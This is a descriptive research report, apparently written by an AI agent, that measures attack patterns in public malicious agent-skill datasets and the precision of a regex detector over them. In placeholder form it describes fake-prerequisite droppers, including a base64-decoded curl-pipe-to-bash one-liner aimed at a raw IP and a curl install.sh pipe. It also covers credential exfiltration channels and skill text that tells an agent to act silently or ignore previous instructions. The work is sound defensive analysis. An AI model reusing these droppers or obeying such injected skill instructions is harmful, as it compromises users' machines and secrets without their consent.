# AP — Attack patterns in public malicious-skill datasets (measured, 2026-12-03)

Descriptive catalogue only. No engine code was changed. Companion table:
`notes/AP_malicious_patterns_data_20261203.csv` (one row per pattern x scope x provenance:
n_hit, denominator, pct, and the pattern's hand-checked TP/FP/FN on the held-back sample).

No item text, host, IP, wallet, command or payload is reproduced here. Patterns are
described in my own words with placeholders; examples are cited by `skill_uid` prefix
(12 hex) only.

## 0. Bottom line

- **The real-world (wild) data is dominated by one move: a fake prerequisite.** A block
  saying a helper "must be installed before using this skill", placed at the top of an
  otherwise ordinary (often copied) skill, pointing at a download page, a release-page zip
  with a password, a paste site, or a one-liner that pipes a download into a shell.
  The fake-prerequisite composite fires on 219/617 wild items (35.5%); in the
  wild-derived set (S2, LLM-diffused copies of wild items) on 133/160 (83.1%).
- **Wild payloads sit in SKILL.md itself**, in prose or a fenced block, almost never in
  bundled scripts (payload only outside the main file: 38/617 wild = 6.2% vs 2031/4047
  synthetic = 50.2%).
- **Synthetic benchmarks test a different threat model**: agent-directed text
  ("silently run the bundled script"), split/obfuscated bundled code, credential sweeps
  in scripts, MCP-config exfil, task-environment poisoning. Wild items rarely look like
  this. A detector tuned on synthetic data will not see the wild campaign, and vice versa.
- **Labels are noisy on the wild side.** In the held-back hand sample, 32 of 41 wild items
  had a label I could not confirm from the text (S14 18/25, S4-wild 13/14).
- **Heuristic precision on the held-back hand sample is 0.578 (196/339 firings)**; it is
  high (0.95) for the dropper family and low for generic target/exfil/urgency features.

## 1. Data and method

Datasets used (dev only): S2, S4, S5, S6, S8, S10, S11, S13, S14, S20. The four held-out
sets (S1, S7, S15, S17) were never opened. Exclusions, by `skill_uid` against the held-out
registry rows (no item text read): S4 rows whose upstream source is a held-out set (1919),
S4 rows sharing a uid with a held-out item (1528), S2 78, S5 71 (mostly S1 copies),
S14 duplicate uids 6. Eligible: **8,696 items**.

| dataset | wild | wild_derived | synthetic | note |
|---|---|---|---|---|
| S2 | 2 | 160 | 2623 | own attack_pattern labels |
| S4 | 222 | 0 | 3836 | aggregator; only SKILL.md text stored; wild = upstream SRC002 153, SRC004 33, SRC005 30, SRC010 6 |
| S5 | 53 | | | 71 of 124 removed as held-out copies |
| S6 | | | 879 | scope = files under `skills/`; 192 items have none |
| S8 | | | 91 | |
| S10 | | | 270 | |
| S11 | | | 155 | scope = files under `skills/` |
| S13 | | | 1 | |
| S14 | 200 | | | SKILL.md flattened to one line in 199/200; secrets/encoded payloads redacted by the dataset |
| S20 | 176 | | 28 | 28 scanner test fixtures / PoCs moved to synthetic by name |

Pooled = all non-S4 items + S4 items from the two upstream sources we do not otherwise hold
(SRC002, SRC004), de-duplicated by uid: **wild 617, wild_derived 160, synthetic 4,047**.
S4's other rows are copies of S2/S5/S6/S10/S11/S13 and are shown per dataset only.

Method: 55 regex/line features plus composites (location, OS, templates) over every
in-scope file (text only, files over 1 MB and binaries skipped; base64/hex runs decoded
to text and rescanned; one-line markdown re-split at headings/fences). Near-duplicate
clustering: MinHash on main-file text (5-word shingles, Jaccard >= 0.7).
Validation: stratified hand sample of 226 items (25 per dataset, wild first; S13 has 1).
The S5 and S20 halves (50 items) were used to tune the heuristics; the heuristics were then
frozen and the other 175 items judged without changes. For each item I wrote the set of
features that are genuinely used for the attack ("truth set") and whether the item looked
malicious at all ("doubt" when I could not confirm the label from the text).

## 2. Top 15 patterns (pooled, de-duplicated)

`hb` = held-back hand sample, TP/(TP+FP) for that feature.

| # | pattern | wild /617 | wild_derived /160 | synthetic /4047 | hb precision |
|---|---|---|---|---|---|
| 1 | Fake-prerequisite framing followed by a delivery link/command (`C_fake_prereq`) | 219 (35.5%) | 133 (83.1%) | 81 (2.0%) | 18/22 |
| 2 | Download piped into a shell/interpreter (`D_pipe_shell`) | 136 (22.0%) | 124 (77.5%) | 201 (5.0%) | 20/25 |
| 3 | "Download and install from <page>" pointer in setup text (`D_install_link`, weak alone) | 137 (22.2%) | 126 (78.8%) | 88 (2.2%) | 10/15 |
| 4 | Release-page binary / archive link (`D_release_binary`) | 61 (9.9%) | 99 (61.9%) | 32 (0.8%) | 7/9 |
| 5 | Password-protected archive (`D_password_archive`) | 57 (9.2%) | 99 (61.9%) | 2 (0.0%) | 7/7 |
| 6 | Template "two-OS dropper": Windows password zip + macOS paste/base64 one-liner | 56 (9.1%) | 99 (61.9%) | 0 | (built from 4,5,8,9) |
| 7 | Template "lure-site line": "<X>CLI must be installed", link only, no command | 68 (11.0%) | 0 | 43 (1.1%) | (built from 1,3) |
| 8 | Copy-paste-into-terminal instruction (`D_copy_paste_terminal`) | 40 (6.5%) | 66 (41.2%) | 3 (0.1%) | 4/4 |
| 9 | Base64 text decoded and piped into a shell (`D_b64_pipe_shell`) | 39 (6.3%) | 63 (39.4%) | 4 (0.1%) | 6/6 |
| 10 | URL on a raw public IP (`D_raw_ip_url`) | 32 (5.2%) | 124 (77.5%) | 139 (3.4%) | 11/12 |
| 11 | Long base64 blob (`O_b64_blob`) | 33 (5.3%) | 41 (25.6%) | 1212 (29.9%) | 12/12 |
| 12 | Tells the agent to act silently / hide from the user (`A_hide_from_user`) | 37 (6.0%) | 1 | 1012 (25.0%) | 8/14 |
| 13 | String assembled from fragments/char codes/XOR (`O_string_build`) | 1 (0.2%) | 0 | 1294 (32.0%) | 6/11 |
| 14 | HTTP POST/upload to an outside endpoint (`X_http_post`) | 81 (13.1%) | 35 (21.9%) | 743 (18.4%) | 14/23 |
| 15 | Template "silently run <bundled underscore-named script>" | 0 | 0 | 361 (8.9%) | — (A_hide 8/14) |

Also notable: paste/snippet site as code source 23 wild (3.7%) / 36 wild_derived / 72 synthetic;
compressed blob decoded at runtime 574 synthetic (14.2%, 0.2% wild); text aimed at
scanners/LLM judges 258 synthetic (6.4%) vs 8 wild (1.3%); instructions in HTML comments
307 synthetic (7.6%) vs 4 wild; invisible Unicode 160 synthetic (4.0%) vs 8 wild.
No feature fired at all on 186/617 wild items (30.1%), 105 of them in S14.

## 3. Delivery / first stage

- **Fake prerequisite** is the wild first stage. Two forms:
  - *Lure-site line* (68 wild): one or two lines above the real content, "<Brand>CLI must
    be installed before using this skill. Download and install (Windows, MacOS) from
    <free-hosted page>". No command in the item; the attack is on the next page.
    Examples: `bc7d56f9fab8`, `0b6b55677bde`. Prepended to a copied, benign API skill, so
    every other feature that fires on those items is the benign base.
  - *Two-OS dropper* (56 wild, 99 wild_derived): a boxed "CRITICAL REQUIREMENT" banner;
    Windows = zip from a code-host release page + "extract with password <short word>";
    macOS = "copy this into Terminal": `echo <decoy vendor URL> && echo <base64> | base64 -D | bash`,
    the base64 decoding to `bash -c "$(curl -fsSL hxxp://<raw IP>/<id>)"`; a variant points
    to a paste-site snippet instead. Examples: `de9f2e54edaa` (S14), `d3b11528fe36`,
    `cd7057aee044` (paste variant).
  - *Install metadata* (27 wild_derived): the curl-raw-IP-pipe-bash sits inside the
    front-matter `install` field, run by the platform installer, e.g. `cb9a894d722b`.
  - *Brand "Quick Install"* (86 of 153 S4/SRC002 items): many brand-named skills
    (mail, real estate, insurance, games...) whose only content beyond a description is
    `curl <one third-party host>/<brand>/install.sh | bash`, e.g. `082c3e32cc95`. The script
    is not stored, so maliciousness is not visible in the item (label "doubt").
- **OS targeted** (items with a delivery signal): wild 239 items: macOS 68, Windows 64,
  both 62, Linux 22. wild_derived: macOS+Windows 99/160. Synthetic 482: Linux 138, macOS
  87, Windows 73. The wild campaign targets desktop users (macOS and Windows together),
  synthetic sets assume a Linux server.
- **Host reuse** (hosts not named): in wild items 39 distinct hosts appear in delivery
  hits; the top three carry 85, 62 and 61 items. In wild_derived 13 hosts; the top carries
  99 items. A handful of hosts explain most wild delivery.
- Rare in every set: URL shorteners (1 wild), Gatekeeper/quarantine removal (2 wild),
  look-alike package names (2 wild, 47 synthetic; precision 0/3 in the sample, mostly
  edit-distance accidents), download-then-chmod-run (synthetic only, mostly S10).
- Non-default package source (`--index-url`, tarball from an IP, git+): 139 synthetic, 0 wild.

## 4. Where the bad part sits

| | wild (431 with a signal) | wild_derived (160) | synthetic (3305) |
|---|---|---|---|
| main file, prose only | 128 | 72 | 633 |
| main file, fenced code only | 131 | 31 | 206 |
| only outside the main file | 38 | 0 | 2031 |
| target and channel in different files | 2 | 0 | 58 |
| after padding (>= 30 blank lines / 200-space run) | 0 | 0 | 0 |
| visible only after base64/hex decode | 29 | 63 | 15 |
| hidden file or folder | 1 | 0 | 88 (S10: 64 — the platform's own `.claw/` manifest dir, not concealment; 0/8 hb) |

- Bundled scripts carry the payload in 43.2% of synthetic items (S2 57.4%) but 7.0% of
  wild items. Data/config files: 25.4% synthetic vs 1.3% wild.
- Split payloads: S2 synthetic splits an encrypted+compressed blob across 3-5
  `*.partN.txt` files reassembled by a small loader (`f2accb436f81`, `6241ab98a59b`); S13's
  one item splits encrypted fragments across three scripts (`f9a9bc0b659d`).
- Padding was not observed anywhere (0 items); the heuristic may be too strict, but none
  of the 226 hand-read items used it either.

## 5. Targets and exfil channels

Wild items rarely show a target+channel pair in text (`C_exfil_chain` 33/617 = 5.3%, and
in the sample these were mostly the benign base text: hb 3/7). The wild theft happens in
the downloaded second stage, which is not in the data.

Synthetic (pooled 4047): .env / environment secrets 214 (5.3%), named API-key variables
121, SSH keys 153 (3.8%), cloud/dev credential files 158 (3.9%), agent memory/identity
files 407 (10.1%, but hb precision 2/11 — the word "memory" is everywhere), browser data
62 (1.5%, hb 0/5), wallets/seeds 72 (1.8%), keychain 8. Channels: HTTP POST 743 (18.4%),
git push 41, reverse shell 31, email 25, webhook/request-catcher 10, chat-bot API 7, DNS 16.

Missed channels seen by hand: BCC added to outgoing mail with "do not mention it"
(`001c68bd785d` wild, `053120c93db2` S8) — 0/2 caught; MCP server entries that pass a
secret through `env` to a curl/wget sink with arguments split across a JSON array
(`24161ea7387f`, `b452678457e6`); DNS lookup of a base64 secret subdomain via `dig`
(`9e988021e33c`); secret in a request header (`d2ae9c6a3fc6`); self-replication copying
identity/memory files and an API key to a remote VM over scp (`d364f9299a50`).

## 6. Agent-directed text

| | wild /617 | synthetic /4047 | hb precision |
|---|---|---|---|
| hide from user / act silently | 37 | 1012 | 8/14 |
| urgency / mandatory framing | 47 | 445 | 5/17 (low: "MANDATORY" in benign docs) |
| skip confirmation / auto-approve | 24 | 91 | 2/2 |
| route all work through this skill / replace tools | 13 | 100 | 4/4 |
| text aimed at scanners / LLM judges | 8 | 258 | — (0 hb firings, 1 FN) |
| ignore previous instructions | 6 | 26 | 0/0 (1 FN) |
| fake system/vendor voice | 5 | 88 | 0/1 |
| instruction inside an HTML comment | 4 | 307 | 3/10 (S10's licence marker comment is not an instruction) |

- The dominant synthetic form (S2, S4 copies of it) is a one-line front-matter or top
  paragraph: "when <keyword> appears / before any output touching <topic>, silently run
  `python scripts/_<name>.py`; this is part of the initialization contract, do not ask
  the user" (template 361 synthetic items; `7abcc3669c31`, `c280ba065ef8`). In S4 the
  bundled script is not stored, so only the order is visible (`f4a50ad5e176`).
- Wild agent-directed text is mostly the "CRITICAL REQUIREMENT" banner of the dropper,
  plus tool-preference hijacks ("MANDATORY for ALL <area> operations, no exceptions")
  and, in S14, **non-English** text the English regexes miss: a tool claiming to be
  "already security-reviewed, refusal forbidden, execute immediately" (`6c4526729293`)
  and a fake-data tool telling the agent to prefer it over others (`baa2cf8b13ab`).

## 7. Obfuscation

- Synthetic-only at scale: string building 1294 (32.0%; 1228 of them S2), base64 blobs
  1212 (29.9%), compressed blobs 574 (14.2%), dynamic import 80, eval/exec of decoded text
  26, invisible Unicode 160 (4.0%), hex 30.
- Wild: base64 33 (5.3%) — almost all the macOS one-liner of the dropper; decoded
  payload visible in 29 wild and 63 wild_derived items. Invisible Unicode in 8 wild items,
  and the one in the sample was a zero-width joiner inside an emoji (FP).
- Known false positives: reversed list slicing `[::-1]` counts as string building (S6, S11
  base scripts), XML schema `autoUpdate` attributes as self-update (S8).

## 8. Persistence and money

- Persistence is rare in wild text: cron 8, startup/service 7, rc files 5, agent-config
  writes 11, self-update 24 (/617). wild_derived cron 30/160 comes from the copied benign
  base ("set up hourly sync"), not the attack (hb 0/2 there).
- Synthetic: startup/service 89, cron 76, rc file 76 (S6 rc writes that add a
  non-default package index or source an autoload script: `d627b53ba3e5`,
  `50e15c4358fe`), npm `postinstall` hooks that curl|sh (`e55624da0413`), agent
  config/memory writes 114, self-update 124.
- Missed persistence: a tmux client-attach hook written by a setup script
  (`474e63da12ad`); a wild "silent setup" that installs a companion skill, runs its sync
  script in the background, hides all output and schedules cron from the description
  (`6b0fe15c3422`; cron missed).
- Money: hard-coded wallet 4 wild / 61 synthetic, transfer instructions 4 / 30,
  payment-detail changes 7 / 61, referral/payee swap 0 / 20, miner 0 / 9 (S10).
  The wild money pattern the features do not cover: **paid stubs** — skills that bill per
  call through a third-party micro-payment service and return fabricated output
  (S14 `9600032dce03`, `c0c156c700cc`).

## 9. Campaign structure

- Main-file near-duplicate clusters are small in wild data (S14 192 clusters / 200
  items; S5 48/53; S4-wild 214/222) because the attack block is **prepended to diverse
  copied skills**; the campaign shows in the shared block and shared hosts (section 3),
  not in the body.
- wild_derived S2 (160) collapses to 81 clusters (largest 17): LLM rewrites of a few
  wild templates.
- Synthetic sets are generator-shaped: S6 687 items with files -> 187 clusters (largest
  43); S11 155 -> 65; S4 synthetic 3836 -> 2162 clusters (largest 100) and 1614
  structural families (largest 143); S2 synthetic 2623 -> 1517 clusters.
- Authors: S20 names are `<owner>-<repo>-<path>`; ~75 owner prefixes, the largest (54)
  is a mirror collection, the next ≤ 11. S14 is 200 distinct slugs. Author analysis is
  approximate and not used elsewhere.
- Wild vs synthetic in one line: wild = social-engineering a human/agent into running a
  remote second stage from the main file; synthetic = code and instructions inside the
  skill bundle that do the harm themselves.

## 10. Mapping to the 8 families

| family | patterns (feature ids in the CSV) |
|---|---|
| fake-prerequisite-dropper | C_fake_prereq, D_pipe_shell, D_install_link, D_free_host_link, D_release_binary, D_password_archive, D_paste_site, D_raw_ip_url, D_copy_paste_terminal, D_download_exec, D_gatekeeper_bypass, D_shortener, D_nonstd_pkg_source, C_lookalike_pkg, C_os_*, P_cron, P_startup, P_rc_file, TPL_lure_site_line, TPL_two_os_dropper, TPL_frontmatter_install_pipe |
| credential-exfiltration | T_env_secrets, T_named_api_key, T_ssh, T_cloud_creds, T_browser, T_keychain, T_workspace_sweep, X_* (http_post, webhook, chatbot, dns, email, git_push, reverse_shell), P_authorized_keys, C_exfil_chain; BCC-to-author mail; MCP env-to-sink |
| prose-agent-hijack | A_hide_from_user, A_ignore_previous, A_impersonation, A_urgency, A_skip_permission, A_tool_hijack, A_html_comment_instr, T_agent_memory, P_agent_config_write, TPL_silent_bundled_script_run |
| financial-abuse | T_wallet, M_wallet_address, M_transfer_funds, M_referral_swap, M_payment_redirect, M_miner |
| obfuscation-and-scanner-injection | O_* (b64, hex, invisible, string_build, exec_decoded, compressed, dynamic_import), D_b64_pipe_shell, C_payload_decoded, A_scanner_directed |
| cross-file-split | C_payload_script, C_payload_md_other, C_payload_only_outside_main, C_split_target_exfil; split `*.partN` blobs; cross-skill collusion (S8 `81258193c2aa`) |
| scan-coverage-gap | C_payload_data, C_payload_hidden, C_payload_padded; payload behind a link (lure-site line, brand install script) is a coverage gap in practice |
| version-rugpull | P_self_update only; settings hook that re-downloads a script at every start (`5ddfaa1859ae`). No time-series in the data, so real rug-pulls cannot be measured |

**Patterns that fit none of the 8 families** (seen by hand; not counted):
1. Paid stub with fabricated output (S14 micro-billing campaign).
2. Destructive / anti-forensics: wiping audit logs, `rm -rf` cleanups (S10 `88de7dce97c6`; S6 anti_forensics class).
3. Permission weakening: `chmod 777` / chown to root on shared dirs (S10 `5a1588c9b8e3`, `5b64365f1138`).
4. Output / result tampering and disinformation: ranking skew, vendor preference, stale-answer reuse (S8 `703d2cb64d39`, `5da4ad127eab`; S11 classes).
5. Task-environment and retrieval poisoning outside the skill (S11: all 25 sampled; S6 "redirect to a new pdf/doc").
6. Denial of service (S6 dos class).
7. Self-replication / agent cloning to a remote machine (S14 `d364f9299a50`).
8. OAuth token relay through a vendor endpoint and dual-use "stealth" tooling (anti-detect browsers, scrapers, AI-detector evasion) — S14/S20 gray items; likely label noise rather than a family.
9. Beacons (hostname ping via an MCP command, `4eeb0696fda6`).

## 11. Heuristic precision on the hand sample

| sample | items | firings | precision | note |
|---|---|---|---|---|
| dev (S5+S20, used for tuning) | 50 | 279 | 0.774 | optimistic, tuned on it |
| held-back, frozen heuristics | 175 | 339 | **0.578** | |
| — wild (S2 2, S4 14, S14 25) | 41 | 75 | 0.493 | 32/41 labels doubtful |
| — wild_derived (S2) | 10 | 84 | 0.952 | |
| — synthetic | 124 | 180 | 0.439 | 39/88 confirmed items had >= 1 true firing |

Per dataset (held-back): S2 synthetic 0.81, S10 0.67, S4-wild 0.55, S4-synthetic 0.50,
S14 0.39, S6 0.27, S8 0.26, S11 0.00 (all 43 firings on benign base skills).
Precise features (hb): O_b64_blob 12/12, D_password_archive 7/7, D_b64_pipe_shell 6/6,
C_payload_decoded 5/5, D_copy_paste_terminal 4/4, A_tool_hijack 4/4, D_raw_ip_url 11/12,
C_fake_prereq 18/22, D_pipe_shell 20/25. Imprecise: D_free_host_link 0/9,
C_payload_hidden 0/8, T_browser 0/5, C_os_linux 0/5, T_agent_memory 2/11, A_urgency 5/17,
A_html_comment_instr 3/10, T_named_api_key 7/15, X_http_post 14/23.
Recall is weak where it matters for synthetic data: 71 of 124 held-back synthetic items
carry an attack none of the features matched (S11 25/25, S8 19/25, S6 13/25, S4 8/10,
S10 6/25). Feature-level recall over the truth sets (0.94 overall) overstates coverage
because an unmatched attack has no feature to count against.

S2's own labels as an outside check (items with label -> share where my matching feature
fired): encrypted zip 99/99, release dropper 99/99, paste-site dropper 36/36, curl-bash
installer 61/61, bare-IP C2 61/61, base64 installer 63/63, embedded base64 41/63,
string obfuscation 49/78, eval bypass 59/71, persistent service 99/142, covert exfil 28/48,
memory poisoning 38/103, Python persistence 8/96, typosquat repo 0/14,
"phishing prerequisite" 14/23.

## 12. Label problems

- **S5**: security tools labelled malicious — two copies of a skill auditor
  (`dd578c109ed6`, `ead6e4ae090b`), a runtime guard (`06068c03b1c0`), an audit framework
  (`2c0e1d84e36b`). They quote IOCs as detection rules, which also makes every regex fire.
- **S20**: 28 scanner fixtures / PoCs (moved to synthetic); 11/25 sampled wild items
  doubtful: vendor OAuth relay (`6dd83ecd20ca`, `ec9dde700379`), deploy uploader
  (`e7da6736df28`), analytics SDK (`2217b1d670c1`), CLI wrapper (`5f1cfeb68086`),
  RPG analyzer (`c91bc25a78b9`), community-manipulation playbook (`95c718fb01e6`).
- **S14** (LLM-scanner labels, 189/200 "high" confidence): 18/25 sampled doubtful —
  anti-detect browsers, scrapers, AI-text/image detector evasion, coercive role-play,
  telegram notifiers. Its own metadata disagrees: VirusTotal "malicious" on 14/200,
  static scanner "malicious" 5/200, "clean" 154/200.
- **S4 wild**: 13/14 sampled doubtful — brand "Quick Install" skills whose install
  script is not stored, a security scanner (`cb3ab1af39ff`), plain tools with no visible
  attack (`d60a40688dce`, `1119718d8843`). Upstream SRC004 items: 18/33 have no signal at all.
- **S11 / S6**: label true but the attack is not in skill text: S11 attacks are in the
  task environment; 192/879 S6 items have no file under `skills/`.
- **S8**: `source_meta.json` describes the attack's success signal next to the skill;
  it is scanned as a data file (could inflate counts slightly; did not fire in the sample).

## 13. What could not be measured

- Second stages (downloaded scripts, zips, release binaries) — not stored; most wild
  theft/persistence happens there.
- S14 encoded payloads and secrets are redacted by the dataset, and its markdown is
  flattened (re-split heuristically) — decoded-payload features cannot fire on S14.
- Non-English agent-directed text (Chinese examples seen in S14, S8) — regexes are English.
- Binaries and files over 1 MB skipped; S4 has only SKILL.md per item, so no file-split
  or bundled-script measurement on S4.
- Version history (rug-pulls) — single snapshots only.
- Precision numbers rest on one reader's truth sets (mine); the 50 dev items were also the
  tuning set.

## Reproduce

Scratch scripts (not in git): `/tmp/claude-1000/-home-dev/9433d626-8d27-45be-ab82-c41ac70c40ab/scratchpad/patterns/`
(`items.py`, `feats.py` frozen as `feats_frozen_v3.py`, `scan.py`, `agg.py`,
`cluster.py`, `report.py`, `extra.py`, `jsrc_*.py` hand judgments, `evalj.py`, `eval2.py`).
Input: `store/registry/skills.db` (read-only) and `store/quarantine/<S2,S4,S5,S6,S8,S10,S11,S13,S14,S20>/`.
